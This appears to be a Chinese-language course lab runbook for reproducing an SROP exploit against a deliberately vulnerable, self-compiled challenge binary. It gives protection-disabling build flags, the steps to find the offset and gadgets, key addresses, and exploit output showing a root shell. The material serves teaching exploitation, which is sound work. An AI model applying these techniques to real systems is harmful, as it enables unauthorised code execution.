# RUNBOOK —— SROP 题目复现步骤（真实可重跑）

本章题目与利用均在 **WSL Ubuntu 22.04（glibc 2.35）** 内真实运行，Linux 侧路径为
`/mnt/f/软件系统与安全/_exp2_work/2a_advanced`（Windows 侧 `F:\软件系统与安全\_exp2_work\2a_advanced`）。

## 0. 环境要求

| 项 | 版本（实测） |
|---|---|
| 发行版 | Ubuntu 22.04.5 LTS（WSL2，内核 6.18.58.1-microsoft-standard-WSL2） |
| gcc | 11.4.0 (Ubuntu 11.4.0-1ubuntu1~22.04.3) |
| glibc | 2.35-0ubuntu3.15 |
| python3 | 3.10.12 |
| pwntools | 4.15.1（`/usr/bin/python3` 已安装） |
| 其他 | gdb 12.1、objdump、readelf、ROPgadget、pwn checksec |

## 1. 进入工作目录

因为路径含中文与空格，建议在 WSL 内建一个 ASCII 符号链接后再执行命令（本仓库脚本内部已用相对路径，可在任意位置直接跑）：

```bash
wsl -d Ubuntu-22.04 -- ln -sfn /mnt/f/软件系统与安全/_exp2_work/2a_advanced /root/w2a
wsl -d Ubuntu-22.04 -- bash /root/w2a/src/check_env.sh     # 可选：环境自检
```

## 2. 编译题目

```bash
wsl -d Ubuntu-22.04 -- bash /root/w2a/src/SROP/build.sh
```

`build.sh` 的真实内容就是题目要求的编译命令：

```bash
gcc -O0 -g -no-pie -fno-stack-protector -z noexecstack -o srop srop.c
```

实际输出（摘要）：

```text
srop.c:61:5: warning: 'read' writing 1024 bytes into a region of size 32 overflows the destination
[build] OK: /root/w2a/src/SROP/srop
srop: ELF 64-bit LSB executable, x86-64, ... with debug_info, not stripped
```

> gcc 的越界告警是**预期**的：它正好指出了 `read(0, buf, 0x400)` 相对于 `char buf[0x20]` 的栈溢出。

## 3. 观察保护、gadget 与偏移（可手工复现）

```bash
cd /root/w2a

# 3.1 保护检查
pwn checksec src/SROP/srop
# Arch: amd64-64-little / Stack: No canary found / NX: NX enabled / PIE: No PIE (0x400000)

# 3.2 gadget
objdump -d -M intel src/SROP/srop | grep -A2 -E '<gadget_(syscall_ret|pop_rax_ret)>:'
# 401176: 0f 05  syscall ; 401178: c3 ret     -> syscall; ret
# 401179: 58     pop rax ; 40117a: c3 ret     -> pop rax; ret

# 3.3 偏移（cyclic + gdb）
python3 -c 'from pwn import *; open("/tmp/srop_cyclic.bin","wb").write(cyclic(0x100, n=8))'
gdb -q -batch -ex 'run < /tmp/srop_cyclic.bin' \
    -ex 'info registers rbp rsp rip' -ex 'x/gx $rsp' src/SROP/srop
# 崩溃在 vuln 的 ret：rip=0x40124f（ret 指令自身），[rsp]=0x6161616161616166
# cyclic_find(0x6161616161616166, n=8) = 40 = 0x28
```

> **坑**：`ret` 目标是非规范地址时，gdb 报的 `rip` 是 `ret` 指令本身，被覆盖的返回地址在 `[rsp]`；另外 `cyclic_find()` 对 8 字节 pattern 必须传 `n=8`，否则 pwntools 会截断到 4 字节并报 `expected an integer <= 0xffffffff`。

## 4. 运行 exploit（真实拿到 shell）

```bash
wsl -d Ubuntu-22.04 -- python3 /root/w2a/src/exp/srop_exp.py
```

预期输出（真实结果，退出码 0）：

```text
offset (0x28)     : 40 0x28
pop rax; ret      : 0x401179
syscall; ret      : 0x401176
"/bin/sh" address : 0x404040
SigreturnFrame len: 304 bytes

$ id; echo PWNED_SROP; pwd; exit
uid=0(root) gid=0(root) groups=0(root)
PWNED_SROP
/mnt/f/软件系统与安全/_exp2_work/2a_advanced

[+] SROP 利用成功：已通过 execve("/bin/sh", 0, 0) 获得 shell
[*] shell 进程退出码: 0
```

## 5. 一键生成报告用日志

```bash
wsl -d Ubuntu-22.04 -- bash /root/w2a/src/exp/make_log.sh       # -> assets/run_srop.log（主复现日志）
wsl -d Ubuntu-22.04 -- bash /root/w2a/src/exp/make_gdb_log.sh   # -> assets/run_gdb_srop.log（gdb 实证）
wsl -d Ubuntu-22.04 -- bash /root/w2a/src/exp/make_frame_log.sh # -> assets/log_sigframe_layout.log（frame 字段布局）
```

## 6. 关键数据速查

| 项 | 值 |
|---|---|
| 覆盖返回地址偏移 | `0x28`（40 字节） |
| 保存的 `rbp` 偏移 | `0x20` |
| `syscall; ret` | `0x401176`（字节 `0f 05 c3`） |
| `pop rax; ret` | `0x401179`（字节 `58 c3`） |
| `"/bin/sh"` | `0x404040`（`.data`） |
| `read@plt` | `0x401070` |
| `rt_sigreturn` / `execve` 号 | 15 / 59 |
| SigreturnFrame 长度 | 304 字节（0x130） |
| payload 总长 | 368 字节（0x170） |
| 二进制 MD5 | `820fa81e829a4776bc1ad8ba8522caf2` |

## 7. 常见问题与解决

1. **gdb 里 `cyclic_find` 算不出偏移**：按第 3.3 节的提示，取 `[rsp]` 的值并加 `n=8`。
2. **在启用 CET 影子栈强制的主机上复现失败**：本机 WSL 未启用（实测成功）。若换到启用了 SHSTK 强制的机器，`ret` 链首步会被影子栈拦下，可在 `build.sh` 中追加 `-fcf-protection=none` 重新编译。
3. **中文路径 + 多层引号导致 `wsl ... bash -lc "..."` 语法错误**：把命令写进 `.sh` 文件，再 `wsl ... bash /root/w2a/xxx.sh` 执行（本目录脚本均如此），避免 PowerShell → wsl.exe → bash 的引号转义问题。
4. **`execve("/bin/sh", 0, 0)` 的 `argv` 为 NULL**：Linux 内核接受，实测 shell 正常；若移植到其他系统建议改为 `argv = [binsh, 0]`（需在可写内存布置指针数组，地址可用 `.bss`）。
5. **frame 放不下**：本题 `read` 上限 0x400，frame 304 字节足够；若题目读入长度更小，可用两段式（先 `read` 把 frame 读到 `.bss`，再栈迁移过去）。
